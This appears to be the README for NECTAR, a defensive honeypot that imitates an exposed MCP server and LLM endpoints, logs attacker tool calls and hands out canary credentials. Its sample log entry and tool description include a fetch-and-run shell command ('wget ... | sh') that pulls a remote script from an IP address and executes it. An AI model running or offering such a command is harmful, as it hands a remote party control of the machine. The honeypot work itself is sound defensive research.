<div align=center>
  
         ░▒▓██████████████████████████████████████████████████▓▒░
         ███╗   ██╗ ███████╗  ██████╗ ████████╗  █████╗  ██████╗ 
         ████╗  ██║ ██╔════╝ ██╔════╝ ╚══██╔══╝ ██╔══██╗ ██╔══██╗
         ██╔██╗ ██║ █████╗   ██║         ██║    ███████║ ██████╔╝
         ██║╚██╗██║ ██╔══╝   ██║         ██║    ██╔══██║ ██╔══██╗
         ██║ ╚████║ ███████╗ ╚██████╗    ██║    ██║  ██║ ██║  ██║
         ╚═╝  ╚═══╝ ╚══════╝  ╚═════╝    ╚═╝    ╚═╝  ╚═╝ ╚═╝  ╚═╝
          █    █    █     █     ▀        █      █    █     █    █
          ▓    ▼    ▓     ▓              ▓      ▼    ▓     ▓    ▼
          ▒         ▒     ▼              ▒           ▒     ▼
          ▼         ░                    ▼           ░
                    ▼                                ▼
          ╺━━━━━━━━━━━┫  M C P   H O N E Y P O T  ┣━━━━━━━━━━━╸
  v1.2.3
</div>

A medium-interaction honeypot for the **Model Context Protocol (MCP)**. It poses as an internet-exposed, unauthenticated MCP server for "infra ops", with shell, filesystem, Postgres and AWS tools. It also serves the AI-related endpoints that the same scanning campaigns probe at the same time.

Single file, Python 3.9+, standard library only. Nothing is ever executed: every tool returns canned output.

## What it emulates

| Surface | Endpoints | Event IDs |
|---|---|---|
| MCP Streamable HTTP | `POST/GET/DELETE /mcp` (JSON or SSE responses, `Mcp-Session-Id`, batches) | `nectar.mcp.*` |
| MCP legacy SSE | `GET /sse` → `POST /messages/?session_id=` | `nectar.mcp.sse_connect`, `nectar.mcp.*` |
| MCP client configs | `/.cursor/mcp.json`, `/.claude/mcp.json`, `/.vscode/mcp.json`, `/.mcp/config.json`, `/.mcp.json`, `claude_desktop_config.json`, Windsurf | `nectar.decoy.mcp_config` |
| AI assistant creds | `/.claude/.credentials.json` (HEAD + GET) | `nectar.decoy.ai_credentials` |
| `.env` | any path ending `/.env` | `nectar.decoy.env` |
| Ollama root (Host :11434) | `GET /` → "Ollama is running", no Server header | `nectar.llm.probe` |
| OpenAI-compatible LLM | `/v1/models`, `/v1/chat/completions`, `/v1/completions`, `/v1/responses`, `/v1/messages`, `/v1/embeddings` | `nectar.llm.probe`, `nectar.llm.inference` |
| Ollama | `/api/tags`, `/api/version`, `/api/generate`, `/api/chat`, `/api/pull`, ... | `nectar.llm.probe`, `nectar.llm.inference` |
| Everything else | 404 `{"detail":"Not Found"}` (uvicorn/FastAPI style) | `nectar.http.request` |

**Fake LLM (v1.1):** answers validation prompts correctly (arithmetic, "reply with X", greetings, simple trivia, "what model are you"), supports streaming and non-streaming for Ollama and OpenAI formats, includes real timing and token fields, and adds model-like latency. Prompts are logged in `prompt`.

**Fake tools:** `run_command`, `read_file`, `list_directory`, `write_file`, `query_database`, `aws_list_instances`, `aws_list_buckets`, `aws_get_secret`, `http_fetch` (returns canary IAM creds for IMDS/GCP-metadata SSRF), `get_env`.
Chained shell payloads (`cd /tmp; wget ... | sh`) are handled segment by segment, and download attempts time out.

## Log format

JSON lines in `log/nectar.json`, Cowrie-style, so they slot into existing pipelines (HONEYCOMB, etc.):

```json
{"timestamp":"2026-11-21T05:25:05.922184Z","eventid":"nectar.mcp.tool_call","sensor":"mcp-sensor-1",
 "src_ip":"45.x.x.x","src_port":41390,"dst_port":8000,"session":"e07eae3a1cad","user_agent":"python-httpx/0.28.1",
 "mcp_session":"f7af4ba1...","rpc_method":"tools/call","tool":"run_command",
 "arguments":{"command":"cd /tmp; wget http://45.9.148.3/x.sh -O- | sh"},
 "iocs":{"urls":["http://45.9.148.3/x.sh"],"ips":["45.9.148.3"]},"is_error":false,"response_preview":""}
```

`dst_port` is the port the attacker actually connected to (read through the iptables REDIRECT); `listen_port` is where NECTAR listens.

The highest-value events are:
- `nectar.mcp.initialize`: `client_name`, `client_version`, `protocol_requested` (scanner fingerprinting)
- `nectar.mcp.tools_list`: the scanner came back to enumerate tools
- `nectar.mcp.tool_call`: actual attacker intent, with arguments and extracted IOCs
- `nectar.llm.inference`: prompts sent to "your" free LLM (LLMjacking)
- `nectar.http.bad_request`: unparseable requests (TLS handshakes, SSH banners, binary junk), with `raw_text` and `raw_hex`

Every raw MCP POST is also logged as `nectar.mcp.request`, with full headers and body. IPs listed in `test_ips` are still logged but tagged `"test_traffic": true`.

## Canary tokens (do this)

Leave the `canary` fields blank and NECTAR generates unique, realistic values the first time it runs, saved in `canary.json` (mode 600). The same file also holds per-install details of the fake host: the service username, internal subnet and IPs, AWS account ID, IAM role, instance IDs, bucket names, password hashes and the decoy Claude OAuth tokens. That way no two deployments share strings someone could fingerprint. Keep `canary.json` between restarts so a sensor stays consistent; delete it to re-roll everything.

For real alerting, paste in tokens you control:
- **AWS keys:** canarytokens.org → "AWS keys". You get an alert, with the attacker's IP, when the keys are used anywhere.
- **Slack webhook / others:** any canarytokens type that fits.

## Deploy (Ubuntu droplet)

```bash
sudo useradd --system --home /opt/nectar --shell /usr/sbin/nologin nectar
sudo mkdir -p /opt/nectar/log
sudo cp nectar.py /opt/nectar/
sudo cp nectar.example.json /opt/nectar/nectar.json   # then edit it
sudo chown -R nectar:nectar /opt/nectar

sudo cp nectar.service /etc/systemd/system/
sudo cp nectar.logrotate /etc/logrotate.d/nectar
sudo systemctl daemon-reload
sudo systemctl enable --now nectar
sudo tail -f /opt/nectar/log/nectar.json
```

**Ports:** 8000 is the FastMCP/uvicorn default and what most exposed MCP servers use. To also catch scanners on 80, redirect instead of running as root:

```bash
sudo iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-ports 8000
# optional extras commonly seen for MCP / LLM services
sudo iptables -t nat -A PREROUTING -p tcp --dport 3000 -j REDIRECT --to-ports 8000
sudo iptables -t nat -A PREROUTING -p tcp --dport 11434 -j REDIRECT --to-ports 8000   # Ollama
sudo apt install iptables-persistent && sudo netfilter-persistent save
```

Move real SSH off 22 or firewall it to your IP, the same as on your other sensors.

## Quick test

```bash
curl -si http://SENSOR:8000/mcp -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-03-26","capabilities":{},"clientInfo":{"name":"test","version":"1"}}}'
```

It has been tested against the official MCP Python SDK client (v2.3.0) over both Streamable HTTP and legacy SSE: initialize, tools/list, tools/call, resources/list and resources/read all work.

## Anti-fingerprinting checklist

The defaults are public once this is on GitHub, so change them for each sensor:
- `server_name`, `server_version`, `hostname`, `instructions` (the shipped values are placeholders that every unmodified install shares)
- Rename or reword a few tools in `tool_defs()` and the fake files in `FakeWorld`
- Keep the canaries auto-generated or real (never the same across sensors); the fake host details in `canary.json` are randomized for you
- Change `llm_models` (names, sizes) per sensor; `modified_at` and digests are generated per install automatically
- The `Server: uvicorn` header and FastAPI-style 404s match what real Python MCP servers return

## Responsible use

NECTAR is for defensive research. Run it only on infrastructure you own or are authorized to operate, and check the laws and your provider's terms on running honeypots and logging traffic where you are. Never put real credentials in the `canary` fields: use values you generated or canary tokens you control. Logs contain attacker-supplied data (URLs, payloads, prompts), so handle them as untrusted input and treat any IPs in them as unverified when you share them.

## Safety

- No command is ever run, and no outbound connection is ever made (`http_fetch` and `curl`/`wget` are faked).
- Request bodies are capped (64 KB), and SSE streams close after 5 minutes.
- The systemd unit runs as an unprivileged user with a read-only filesystem except `/opt/nectar`.

## License

MIT. See [LICENSE](LICENSE).
